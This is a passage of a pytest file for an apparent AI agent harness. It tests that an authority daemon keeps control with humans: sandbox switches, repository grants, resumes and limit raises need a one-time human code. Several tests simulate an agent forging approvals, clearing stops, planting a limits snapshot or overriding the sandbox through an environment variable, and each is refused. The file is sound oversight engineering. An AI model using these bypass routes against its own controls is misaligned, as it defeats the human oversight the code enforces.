        "droneSandbox": "off", "allowUnmeteredDrones": True, "allowRepositories": True, "allowHarnessSource": True,
        "subscriptionProviders": ["opencode-go", "expensive-api"]}))
    st = B.borg_settings(store)
    assert st["droneSandbox"] == "auto" and not st["allowUnmeteredDrones"]
    assert not st["allowRepositories"] and not st["allowHarnessSource"]
    assert st["subscriptionProviders"] == ["opencode-go"]
    for sw in ("sandboxOff", "unmeteredDrones", "repositories", "harnessSource"):
        rc, out = B.authority_human_act({"kind": "switch-on", "params": {"switch": sw}}, code=env.fresh_code())
        assert rc == 0, out
    rc, out = B.authority_human_act({"kind": "providers-add", "params": {"providers": ["expensive-api"]}},
                                    code=env.fresh_code())
    assert rc == 0 and "COUNT AS SUBSCRIPTION" in out["request"]["description"]
    st = B.borg_settings(store)
    assert st["droneSandbox"] == "off" and st["allowUnmeteredDrones"] and st["allowRepositories"]
    assert st["allowHarnessSource"] and st["subscriptionProviders"] == ["opencode-go", "expensive-api"]
    assert B.authority_call("feature-off", feature="sandboxOff")["ok"]      # anyone may switch off
    assert B.borg_settings(store)["droneSandbox"] == "auto"
    # The sandbox launcher: BORG_SANDBOX=off is not honoured while sandboxOff is off at the daemon.
    from harness import sandbox
    seen = {}
    monkeypatch.setattr(sandbox, "AUTHORITY_CONFIG", env.config)
    monkeypatch.setattr(sandbox, "_authority_allows_sandbox_off", lambda: B.authority_switch_on("sandboxOff") is True)
    monkeypatch.setattr(sandbox, "run_contained", lambda cmd, ws, hide, setting, timeout: seen.update(setting=setting) or 0)
    monkeypatch.setenv("BORG_SANDBOX", "off")
    assert sandbox.main(["--workspace", str(tmp_path), "-c", "true"]) == 0 and seen["setting"] is None


# ------------------------------------------------------ S2-8: daemon down, ordinary work goes on

@ROOT_ONLY
def test_s2_daemon_down_queen_chat_goes_on_within_the_published_limits(env, tmp_path):
    store = tmp_path / "swarms"
    store.mkdir()
    store2, ws, sid = _mission(tmp_path / "m")
    assert B.authority_call("limits-lower", limits={"queenMaxTokensPerDay": 50000})["ok"]
    snap = env.run_dir / "snapshot.json"
    assert json.loads(snap.read_text())["ceiling"]["queenMaxTokensPerDay"] == 50000
    assert stat.S_IMODE(snap.stat().st_mode) == 0o644 and snap.stat().st_uid == env.daemon.pw_uid
    env.stop()
    st = B.borg_settings(store)
    assert st["queenMaxTokensPerDay"] == 50000 and "queen" not in st["limitsProblem"]
    assert st["globalMaxTokensPerDay"] == 1 and st["claudeMode"] is False and st["internetAccess"] is False
    got = B.queen_chat_reserve(store, 100, 100)
    assert got["ok"], got
    # Without a snapshot: the file's limits (none here), still no clamp on the chat.
    snap.unlink()
    assert B.borg_settings(store)["queenMaxTokensPerDay"] is None
    assert B.queen_chat_reserve(store, 100, 100)["ok"]
    # A snapshot someone else wrote is ignored.
    snap.write_text(json.dumps({"ceiling": {"queenMaxTokensPerDay": 10 ** 9, "maxConcurrency": 64}}))
    os.chown(snap, env.agent.pw_uid, env.agent.pw_gid)
    assert B.authority_snapshot_file() is None
    assert B.borg_settings(store)["maxConcurrency"] <= 3
    # Everything that needs a decision stays held.
    assert B.authority_held(str(ws)) and B.queen_dispatch(store2, sid, "task")[0] == 3


# ------------------------------------------------------ S2-6: checks no test used to catch

@ROOT_ONLY
def test_s2_dispatch_needs_the_daemons_repository_grant(env, tmp_path, monkeypatch):
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: (B._find_task(s, "b1")[1].update(requiresApproval=False, status="pending"),
                                 s.update(repositories=[{"name": "other", "path": str(tmp_path), "granted": True}])))
    monkeypatch.setenv("BORG_DRONE_CMD", f"{sys.executable} -c pass {{prompt}}")
    rc, out = B.queen_dispatch(store, sid, "task")
    assert rc == 3 and "waits until a person grants" in out["reason"], out


@ROOT_ONLY
def test_s2_drone_mounts_only_daemon_granted_repositories(env, tmp_path, monkeypatch):
    from harness import drone as D
    store, ws, sid = _mission(tmp_path)
    repo = {"name": "other", "path": str(tmp_path / "other"), "granted": True}
    (tmp_path / "other").mkdir()
    _edit(store, sid, lambda s: (B._find_task(s, "b1")[1].update(requiresApproval=False, status="running"),
                                 s.update(repositories=[repo])))
    (store.parent / "borg-settings.json").write_text(json.dumps({"allowRepositories": True}))
    assert B.authority_human_act({"kind": "switch-on", "params": {"switch": "repositories"}}, code=env.fresh_code())[0] == 0
    mounted = []

    class Stop(Exception):
        pass

    def stop(ctx):
        raise Stop()
    monkeypatch.setattr(D, "RepositorySource", lambda *a, **k: mounted.append(a[1]))
    monkeypatch.setattr(D, "DroneRegistry", stop)

    def go():
        with pytest.raises(Stop):
            D.run_drone("x", "builder", ws, store=store, swarm=sid, task="b1", root=tmp_path / "root",
                        provider=object(), label="fake")
    go()
    assert mounted == []                       # the store's flag alone mounts nothing
    sw = B._load_swarm(store, sid)
    assert B.authority_human_act(B.authority_task_fields(sw, "repo:other"), code=env.fresh_code())[0] == 0
    go()
    assert mounted == ["other"]                # control: granted at the daemon


@ROOT_ONLY
def test_s2_resume_spends_a_resume_grant(env, tmp_path):
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: s.update(active=False, halted=True, haltKind="breaker", haltReason="breaker"))
    rc, out = B.queen_resume(store, sid, reset_failures=True)      # no stop at the daemon, no grant
    assert rc == 3 and "resuming is a human act" in out["reason"], out
    rc, d = B.authority_human_act({"kind": "resume", "mission": sid, "workspace": str(ws)}, code=env.fresh_code())
    assert rc == 0, d
    assert B.queen_resume(store, sid, reset_failures=True)[0] == 0


@ROOT_ONLY
def test_s2_run_loop_needs_the_daemons_approval(env, tmp_path, monkeypatch):
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: B._find_task(s, "b1")[1].update(approved=True, status="pending"))   # forged
    monkeypatch.setenv("BORG_DRONE_CMD", f"{sys.executable} -c pass {{prompt}}")
    rc, out = B.queen_run(store, sid, timeout=10)
    assert out.get("dispatchedThisRun") == 0, out


@ROOT_ONLY
@pytest.mark.skipif(not shutil.which("script"), reason="needs script(1)")
def test_s2_extend_needs_the_daemon_even_in_a_terminal(env, tmp_path):
    store = tmp_path / "swarms"
    store.mkdir()
    brain = _wrapper(tmp_path, env.config)
    cmd = f"printf '5000\\n\\n' | script -qc \"{brain} swarm extend --tokens 5000 --reason x\" /dev/null"
    r = _run(["bash", "-c", cmd], store)
    assert "needsCode" in r.stdout or "a person must give the one-time code" in r.stdout, r.stdout + r.stderr
    assert not (tmp_path / "budget-grants.jsonl").exists()
    assert env.call({"op": "status"})["extends"] == []


@ROOT_ONLY
def test_s2_web_feature_switch_and_limit_raise_need_the_code(env, tmp_path, monkeypatch):
    from harness.web import ApiError, WebApp
    store, ws, sid = _mission(tmp_path)
    monkeypatch.setenv("BORG_SWARM_DIR", str(store))
    monkeypatch.setenv("UNIMATRIX_WORKSPACE", str(ws))
    app = WebApp(tmp_path / "root")
    app.mission_hub().store = store
    for body in ({"internet": {"internetAccess": True}}, {"claude": {"claudeMode": True, "claudeSession": None}}):
        with pytest.raises(ApiError) as e:
            app._authorize_features(body)
        assert e.value.status == 428, body
    feats = env.call({"op": "status"})["features"]
    assert not feats["internet"]["on"] and not feats["claude"]["on"]
    app.set_budget_limits({"globalMaxTokensPerDay": 50000})                 # lowering: no code
    with pytest.raises(ApiError) as e:
        app.set_budget_limits({"globalMaxTokensPerDay": 90000})
    assert e.value.status == 428
    assert env.call({"op": "status"})["ceiling"]["globalMaxTokensPerDay"] == 50000


@ROOT_ONLY
def test_s2_harness_cli_switches_need_the_code(env, monkeypatch):
    from harness.cli import _authority_feature
    monkeypatch.setattr(B, "_authority_read_code", lambda *a, **k: "")
    for feature in ("internet", "claude"):
        why = _authority_feature(B, feature, True)
        assert why, feature
    feats = env.call({"op": "status"})["features"]
    assert not feats["internet"]["on"] and not feats["claude"]["on"]


@ROOT_ONLY
def test_s1_consume_is_bound_for_resume_and_deploy_over_stop(env):
    """S1 mutation survivors: deploy-over-stop consume ignoring the workspace,
    resume consume ignoring the mission."""
    for kind, fields, wrong, right in (
            ("deploy-over-stop", {"workspace": f"{WS}/a"}, {"workspace": f"{WS}/b"}, {"workspace": f"{WS}/a"}),
            ("resume", {"mission": "swarm-a"}, {"mission": "swarm-b"}, {"mission": "swarm-a"})):
        rid = env.call({"op": "request", "kind": kind, **fields})["request"]["id"]
        assert env.call({"op": "decide", "request": rid, "code": env.fresh_code(), "decision": "approve"})["ok"]
        assert not env.call({"op": "consume", "kind": kind, **wrong})["ok"], kind
        assert env.call({"op": "consume", "kind": kind, **right})["ok"], kind


@ROOT_ONLY
def test_s1_level2_only_configured_humans_decide(env2):
    """S1 mutation survivor: humanUids membership. A uid that is neither
    agent nor human (nobody) is refused, code or not."""
    rid = env2.call({"op": "request", "kind": "resume", "mission": "m"})["request"]["id"]
    prog = (f"import sys; sys.path.insert(0, {str(REPO / 'authority')!r}); import authority as A, json\n"
            f"print(json.dumps(A.call(A.load_config({env2.config!r})[0], {{'op': 'decide', 'request': {rid!r}, "
            f"'code': {env2.code(1)!r}, 'decision': 'approve'}})))")
    r = subprocess.run(["setpriv", "--reuid=65534", "--regid=65534", "--clear-groups", sys.executable, "-I", "-c", prog],
                       capture_output=True, text=True, timeout=30)
    out = json.loads(r.stdout)
    assert not out["ok"] and "not one of the configured humans" in out["reason"], out


@ROOT_ONLY
def test_s2_stop_is_retried_while_the_daemon_is_busy(env, tmp_path, monkeypatch):
    """At level 1 the agent shares the operator's uid, so reserved slots do
    not help: the stop tries again with backoff until the daemon takes it."""
    store, ws, sid = _mission(tmp_path)
    real, calls = B.authority_call, []

    def busy_twice(op, **kw):
        if op == "stop":
            calls.append(op)
            if len(calls) <= 2:
                return {"ok": False, "reason": "busy", "busy": True}
        return real(op, **kw)
    monkeypatch.setattr(B, "authority_call", busy_twice)
    rc, out = B.queen_stop(store, sid)
    assert out["authority"] == "stop recorded" and len(calls) == 3, (out, calls)
    assert "authorityStopPending" not in B._load_swarm(store, sid)


def test_s1_connection_slots_keep_room_for_people():
    """Unit check of the daemon's slot accounting (the live test above uses
    one agent uid; here the general pool is filled by many)."""
    s = A.Slots([1000])
    agents = [u for u in range(2000, 2100)]
    taken = sum(1 for u in agents for _ in range(A.PER_UID_CONNECTIONS + 2) if s.take(u))
    assert taken == A.MAX_CONNECTIONS - A.HUMAN_RESERVED            # the general pool only
    assert sum(1 for u in agents[:1] for _ in range(3) if s.take(u)) == 0
    assert all(s.take(1000) for _ in range(A.HUMAN_RESERVED // 2)) and all(s.take(0) for _ in range(A.HUMAN_RESERVED // 2))
    assert not s.take(1000)                                          # now everything is taken
    s2 = A.Slots([])
    assert sum(1 for _ in range(50) if s2.take(3000)) == A.PER_UID_CONNECTIONS   # one uid: at most 8
    s2.give(3000)
    assert s2.take(3000)


@ROOT_ONLY
def test_s1_deploy_is_refused_while_the_daemon_holds_the_workspace(env, tmp_path):
    """The agent clears the stop in the store: the daemon's stop still holds
    a new deployment there."""
    store, ws, sid = _mission(tmp_path)
    assert B.queen_stop(store, sid)[1]["authority"] == "stop recorded"
    _edit(store, sid, lambda s: (s.update(active=False, halted=False, haltReason=None), s.pop("stopRequested", None),
                                 s.pop("haltKind", None)))
    rc, out = B.queen_deploy(store, "other", cwd=str(ws), new=True)
    assert rc == 2 and out.get("needsCode") and "stopped by the operator" in out["reason"], out


@ROOT_ONLY
def test_s1_run_loop_itself_holds_on_a_recorded_stop(env, tmp_path, monkeypatch):
    """The run loop checks the daemon's stop before it dispatches anything
    (dispatch checks again, but the loop must not even try)."""
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: B._find_task(s, "b1")[1].update(requiresApproval=False, status="pending"))
    assert B.queen_stop(store, sid)[1]["authority"] == "stop recorded"
    _edit(store, sid, lambda s: (s.update(active=True, halted=False), s.pop("stopRequested", None)))
    tried = []

    def bind(*a, **k):
        tried.append(a)
        raise RuntimeError("a task was bound")
    monkeypatch.setattr(B, "_queen_bind_task", bind)
    try:
        B.queen_run(store, sid, timeout=10)
    except RuntimeError:
        pass
    assert tried == []


@ROOT_ONLY
def test_s1_trusted_client_as_the_daemon_user_can_decide_at_level2(env2):
    """The documented trustworthy way to decide (the client run as
    collective-auth) works at level 2 too, and prints the escaped text."""
    rid = env2.call({"op": "request", "kind": "resume", "mission": "m"})["request"]["id"]
    prog = (f"import sys; sys.path.insert(0, {str(REPO / 'authority')!r}); import authority as A, json\n"
            f"print(json.dumps(A.call(A.load_config({env2.config!r})[0], {{'op': 'decide', 'request': {rid!r}, "
            f"'code': {env2.code(1)!r}, 'decision': 'approve'}})))")
    r = subprocess.run(E.as_user(E.DAEMON_USER) + [sys.executable, "-I", "-c", prog], capture_output=True, text=True,
                       timeout=30)
    assert json.loads(r.stdout)["ok"], r.stdout + r.stderr
